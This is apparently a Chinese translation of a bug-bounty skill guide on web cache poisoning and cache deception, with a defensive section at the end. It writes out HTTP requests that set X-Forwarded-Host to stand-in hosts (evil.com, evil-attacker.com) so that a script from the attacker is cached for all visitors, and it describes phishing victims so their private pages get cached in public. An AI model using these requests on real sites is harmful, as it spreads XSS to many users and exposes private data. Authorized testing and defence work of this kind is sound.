---
name: web-cache-poisoning-deception
title: Web 缓存投毒
description: 通过操纵未纳入缓存键的输入（HTTP 头、主机名）来识别并利用 Web 缓存投毒漏洞，迫使缓存服务器（CDN 或反向代理）保存恶意响应，并将其提供给随后请求同一合法 URL 的所有用户。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [web-cache-poisoning, unkeyed-inputs, cdn-security, xss, cache-deception, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/web-cache-poisoning-deception/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Web 缓存投毒

## 使用场景
- 当目标为使用 Cloudflare、Fastly、Akamai 或 Varnish 等激进内容缓存层的高流量 Web 应用时。
- 当你发现依赖 HTTP 头（例如 `X-Forwarded-Host`）而非 URL 参数的跨站脚本（XSS）或开放重定向漏洞时。
- 用于执行大规模攻击：仅利用缓存服务器一次，即可危及数千名访问标准页面（如 `/index.html`）的无辜用户。


## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：缓存架构侦察

```http
# 概念：你需要理解缓存服务器如何判定请求是否相同。
# CDN 通常基于 URL 路径与 Host 头来"键控"缓存。
# "未键控"输入是指缓存在匹配文件时忽略、
# 但后端应用仍会处理的请求头。

# 1. 通过查看 HTTP 响应头识别活跃缓存：
HTTP/1.1 200 OK
X-Cache: HIT      # 表示响应来自缓存
Age: 15           # 表示缓存文件已存在 15 秒
Cache-Control: public, max-age=1800 # 生存时间为 30 分钟

# 2. 为安全测试而击穿缓存（关键规则！）
# 始终附加随机查询参数，以免测试时污染生产流量。
GET /?cb=xyz123 HTTP/1.1
```

### 阶段 2：寻找未键控输入（Param Miner）

```text
# 概念：我们需要找到能改变后端响应、
# 却不改变缓存键的 HTTP 头。

# 1. 在 Burp Suite Professional 中使用 "Param Miner" 扩展。
# 右键请求 -> Extensions -> Param Miner -> "Guess headers"。

# 2. 手动探测示例：
GET /?cb=xyz123 HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# 3. 分析后端响应：
HTTP/1.1 200 OK
<script src="https://evil.com/static/vendor.js"></script>

# 发现：后端根据我们的 `X-Forwarded-Host` 头动态生成了 <script> 标签。
# 由于 `X-Forwarded-Host` 未纳入缓存键，这具有高度可利用性。
```

### 阶段 3：利用 Web 缓存投毒

```text
# 目标：迫使 CDN 保存我们的恶意响应并提供给所有人。

# 1. 准备你的恶意 payload 服务器（evil.com/static/vendor.js）
# 文件内容为：alert(document.domain)

# 2. 执行投毒（针对线上、未做缓存击穿的路径）
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# 持续发送该请求，直到缓存 TTL 过期（或缓存被逐出）。
# 最终，CDN 会将你的请求转发到后端。
# 后端会返回恶意脚本源。
# CDN 会将此响应保存（HIT）到键 `GET target.com/` 的缓存中。

# 3. 验证：
# 在浏览器中正常加载首页。
GET / HTTP/1.1
Host: target.com

# 页面加载，但由于 CDN 提供了被投毒的缓存副本，XSS 立即执行。
```

### 阶段 4：Web 缓存欺骗（另一种攻击）

```text
# 概念：与其投毒公开页面，不如诱骗受害者将其
# 私有数据缓存到一个公开的静态路径上。

# 场景：CDN 缓存所有 `.css` 文件，忽略查询参数或 Cookie。
# 正常请求：`GET /profile` -> Cache: MISS（私有数据）
# 恶意请求：`GET /profile/avatar.css` -> Cache: HIT（因为 .css 扩展名）

# 1. 攻击者向受害者发送钓鱼链接：
# https://target.com/profile/avatar.css

# 2. 受害者点击链接。后端将 `/avatar.css` 当作路由错误忽略，
# 并返回受害者的私有 `/profile` 仪表盘数据。

# 3. CDN 看到 URL 上的 `.css` 扩展名，认为这是静态公开内容，
# 于是缓存了受害者的私有 profile HTML！

# 4. 攻击者访问 `https://target.com/profile/avatar.css`，查看受害者被缓存的 profile。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Identify Caching Architecture] --> B{Does application reflect custom headers?}
    B -->|Yes| C[Test X-Forwarded-Host, X-Original-URL]
    C --> D{Does response vary based on header?}
    D -->|Yes| E[Execute Poisoning to store XSS in cache]
    B -->|No| F{Does CDN cache based on file extensions?}
    F -->|Yes| G[Test Web Cache Deception by appending .css to private endpoints]
```


## 🔵 蓝队检测与防御
- **严格的缓存键**：确保后端应用用于改变响应的任何 HTTP 头（例如 `X-Forwarded-Host`、`Origin`）都被显式加入 CDN 的缓存键配置（即 "Vary" 头）。
- **禁用高风险请求头**：如果你的应用并不依赖 `X-Forwarded-Host` 或 `X-Original-URL`，就配置边缘反向代理在请求到达后端应用之前完全丢弃这些头。
- **严格路由（防御缓存欺骗）**：后端应用框架必须实施严格路由。对 `/profile/style.css` 的请求若该文件不存在，必须返回 404 错误，而不是优雅降级并渲染用户的仪表盘数据。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Web 缓存投毒 | 操纵缓存使其存储恶意内容并分发给用户 |
| Web 缓存欺骗 | 诱骗用户迫使缓存将其敏感私有内容保存到可公开访问的缓存路径上 |
| 未键控输入 | CDN 在判断请求是否匹配已存储缓存文件时完全忽略的 HTTP 头或参数 |
| 缓存击穿 | 添加随机查询参数，确保请求绕过已有缓存文件并获取最新数据 |

## 输出格式
```
漏洞赏金报告：经由 Web 缓存投毒的存储型 XSS
=====================================================
漏洞：Web 缓存投毒导致存储型 XSS
严重程度：高（CVSS 8.2）
目标：GET /dashboard

描述：
应用的 Cloudflare 缓存配置高度依赖 URL 路径，却忽略了 `X-Forwarded-Host` HTTP 头（未键控输入）。后端应用使用该头动态重写资源路径。在缓存恰好过期的时刻发送带有恶意 `X-Forwarded-Host` 头的请求，攻击者即可投毒 `/dashboard` 路径。

复现步骤：
1. 通过 `Age` HTTP 响应头识别缓存过期计时器。
2. 在缓存归零的精确时刻发送以下请求：
   GET /dashboard HTTP/1.1
   Host: target.com
   X-Forwarded-Host: evil-attacker.com
3. Cloudflare 边缘节点向后端请求该页面。后端以 `<script src="https://evil-attacker.com/app.js">` 构造页面。
4. Cloudflare 缓存该 payload。
5. 接下来 30 分钟内所有访问 `/dashboard` 的企业用户都会被提供该恶意脚本，从而执行 XSS。

影响：
大规模账户接管。利用无需受害者任何交互，只需访问合法落地页。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- PortSwigger：[Web cache deception](https://portswigger.net/web-security/web-cache-deception)
- HackTricks：[Cache Deception & Poisoning](https://book.hacktricks.xyz/pentesting-web/cache-deception)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/web-cache-poisoning-deception/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
